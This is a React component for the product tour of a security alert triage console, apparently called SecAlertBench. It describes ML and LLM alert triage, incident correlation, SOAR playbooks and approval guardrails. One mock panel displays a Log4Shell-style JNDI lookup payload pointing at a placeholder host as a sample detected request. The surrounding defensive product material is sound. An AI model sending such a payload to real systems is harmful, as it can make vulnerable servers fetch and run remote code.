"use client";

import Link from "next/link";
import { useState } from "react";
import { ArrowRight, CheckCircle2, GitMerge, ShieldCheck, Workflow } from "lucide-react";

type TourTabId = "triage" | "graph" | "playbooks" | "policy";

const TOUR_TABS: {
  id: TourTabId;
  label: string;
  title: string;
  bullets: string[];
}[] = [
  {
    id: "triage",
    label: "Alert Triage",
    title: "3-Stage Grounded Investigation Workspace",
    bullets: [
      "Stage 1 XGBoost scores raw HTTP/SIEM payloads in ~5–25ms to filter noise.",
      "Stage 2 LLM cites exact substrings from raw telemetry and Threat Intel.",
      "Stage 3 programmatic verifier escalates any hallucinated or low-confidence output.",
    ],
  },
  {
    id: "graph",
    label: "Incident Graph",
    title: "Automatic Kill-Chain Correlation & Entity Graph",
    bullets: [
      "Correlates multi-step attacks sharing the same source IP within a 60-minute window.",
      "Maps rules and URIs deterministically to MITRE ATT&CK techniques.",
      "Visualizes Source IP → Targeted URIs → MITRE → SOAR Outcome at a glance.",
    ],
  },
  {
    id: "playbooks",
    label: "Visual Playbooks",
    title: "Interactive Node Canvas Bound to Live Policies",
    bullets: [
      "Inspect every step from Live/Honeypot Trigger through Discord & Block IP.",
      "Conditional branches route True Positives, Escalations, and False Positives.",
      "Click any node to configure dry-run mode or human-in-the-loop approvals.",
    ],
  },
  {
    id: "policy",
    label: "Policy & Memory",
    title: "Teach the AI & Enforce Autonomy Guardrails",
    bullets: [
      "Persist organization-specific context rules directly into SQLite.",
      "Active rules are injected into Stage 2 analyst prompts automatically.",
      "Toggle active vs. dry-run SOAR execution without touching code or .env.",
    ],
  },
];

export function WorkspaceTour() {
  const [active, setActive] = useState<TourTabId>("triage");
  const current = TOUR_TABS.find((t) => t.id === active) || TOUR_TABS[0];

  return (
    <section id="tour" className="border-t border-zinc-200 bg-[#FAFAFA] py-16">
      <div className="mx-auto max-w-6xl px-6">
        <div className="text-center">
          <h2 className="text-2xl font-bold tracking-tight text-zinc-950 sm:text-3xl">
            Inside the SecAlertBench Console
          </h2>
          <p className="mt-2 text-sm text-zinc-600">
            Explore the four core analyst workflows built into{" "}
            <code className="rounded bg-zinc-200/70 px-1.5 py-0.5 font-mono text-xs text-zinc-800">
              /console
            </code>
            .
          </p>
        </div>

        {/* Sleek Tab Selector */}
        <div className="mt-8 flex flex-wrap justify-center gap-2">
          {TOUR_TABS.map((tab) => {
            const isSelected = tab.id === active;
            return (
              <button
                key={tab.id}
                type="button"
                onClick={() => setActive(tab.id)}
                className={`rounded-full border px-4 py-1.5 text-xs font-semibold transition ${
                  isSelected
                    ? "border-zinc-950 bg-zinc-950 text-white shadow-sm"
                    : "border-zinc-200 bg-white text-zinc-600 hover:border-zinc-300 hover:text-zinc-950"
                }`}
              >
                {tab.label}
              </button>
            );
          })}
        </div>

        {/* 2-Column Tour Panel */}
        <div className="mt-8 grid items-center gap-8 rounded-2xl border border-zinc-200 bg-white p-6 shadow-sm lg:grid-cols-12 lg:p-8">
          <div className="space-y-5 lg:col-span-5">
            <h3 className="text-xl font-bold text-zinc-950">{current.title}</h3>
            <ul className="space-y-3 text-sm text-zinc-600">
              {current.bullets.map((b) => (
                <li key={b} className="flex items-start gap-2.5">
                  <CheckCircle2 className="mt-0.5 h-4 w-4 shrink-0 text-rose-600" />
                  <span>{b}</span>
                </li>
              ))}
            </ul>
            <Link
              href="/console"
              className="inline-flex items-center gap-1.5 text-xs font-semibold text-indigo-600 hover:text-indigo-700"
            >
              Open in Console
              <ArrowRight className="h-3.5 w-3.5" />
            </Link>
          </div>

          {/* Handcrafted Obsidian Mini-UI Illustration */}
          <div className="lg:col-span-7">
            <div className="rounded-xl border border-zinc-800 bg-[#09090B] p-5 text-[#F4F4F5] shadow-xl">
              {active === "triage" && (
                <div className="space-y-3 text-xs">
                  <div className="flex items-center justify-between border-b border-white/[0.08] pb-2.5">
                    <span className="font-mono text-indigo-300">LIVE-0014 · T1190</span>
                    <span className="rounded-full border border-rose-500/40 bg-rose-500/15 px-2.5 py-0.5 font-mono text-[10px] text-rose-300">
                      TRUE POSITIVE
                    </span>
                  </div>
                  <div className="grid grid-cols-3 gap-2 font-mono text-[11px]">
                    <div className="rounded-lg border border-white/[0.08] bg-[#0F0F12] p-2.5">
                      <div className="text-[#71717A]">Stage 1</div>
                      <div className="mt-1 text-indigo-300">99.4%</div>
                    </div>
                    <div className="rounded-lg border border-white/[0.08] bg-[#0F0F12] p-2.5">
                      <div className="text-[#71717A]">Citations</div>
                      <div className="mt-1 text-emerald-300">3 / 3 Verified</div>
                    </div>
                    <div className="rounded-lg border border-white/[0.08] bg-[#0F0F12] p-2.5">
                      <div className="text-[#71717A]">AbuseIPDB</div>
                      <div className="mt-1 text-rose-300">88 / 100</div>
                    </div>
                  </div>
                  <div className="rounded-lg border border-emerald-500/25 bg-emerald-500/5 p-3 font-mono text-[11px] text-emerald-200">
                    ✓ req_body: &quot;${"{jndi:ldap://example.invalid/a}"}&quot;
                  </div>
                </div>
              )}

              {active === "graph" && (
                <div className="space-y-3 text-xs">
                  <div className="flex items-center gap-2 border-b border-white/[0.08] pb-2.5 font-mono text-indigo-300">
                    <GitMerge className="h-3.5 w-3.5" />
                    <span>INC-0001 · 4 Correlated Alerts</span>
                  </div>
                  <div className="grid grid-cols-4 gap-2 text-center font-mono text-[10px]">
                    <div className="rounded-lg border border-rose-500/35 bg-rose-500/10 p-2.5 text-rose-200">
                      203.0.113.45
                    </div>
                    <div className="rounded-lg border border-white/[0.1] bg-[#0F0F12] p-2.5 text-[#F4F4F5]">
                      /.env · /login
                    </div>
                    <div className="rounded-lg border border-indigo-500/35 bg-indigo-500/10 p-2.5 text-indigo-200">
                      T1552, T1190
                    </div>
                    <div className="rounded-lg border border-emerald-500/35 bg-emerald-500/10 p-2.5 text-emerald-200">
                      SOAR Contained
                    </div>
                  </div>
                </div>
              )}

              {active === "playbooks" && (
                <div className="space-y-3 text-xs">
                  <div className="flex items-center gap-2 border-b border-white/[0.08] pb-2.5 font-mono text-emerald-300">
                    <Workflow className="h-3.5 w-3.5" />
                    <span>Visual SOAR Canvas</span>
                  </div>
                  <div className="flex items-center justify-between gap-1.5 font-mono text-[10px]">
                    {["Ingest", "XGBoost", "Intel", "LLM", "Gate", "Discord"].map((n) => (
                      <div
                        key={n}
                        className="flex-1 rounded-lg border border-white/[0.1] bg-[#0F0F12] py-2 text-center text-[#F4F4F5]"
                      >
                        {n}
                      </div>
                    ))}
                  </div>
                </div>
              )}

              {active === "policy" && (
                <div className="space-y-2.5 text-xs">
                  <div className="flex items-center gap-2 border-b border-white/[0.08] pb-2.5 font-mono text-indigo-300">
                    <ShieldCheck className="h-3.5 w-3.5" />
                    <span>SQLite Context Rules &amp; Guardrails</span>
                  </div>
                  <div className="rounded-lg border border-white/[0.08] bg-[#0F0F12] px-3 py-2 font-mono text-[11px] text-emerald-300">
                    ACTIVE: &quot;Treat /health 404 probes as benign&quot;
                  </div>
                  <div className="flex gap-2 font-mono text-[10px]">
                    <span className="rounded border border-white/[0.1] bg-[#0F0F12] px-2 py-1 text-[#A1A1AA]">
                      soar_mode: dry_run
                    </span>
                    <span className="rounded border border-amber-500/35 bg-amber-500/10 px-2 py-1 text-amber-300">
                      require_approval_block_ip: ON
                    </span>
                  </div>
                </div>
              )}
            </div>
          </div>
        </div>
      </div>
    </section>
  );
}

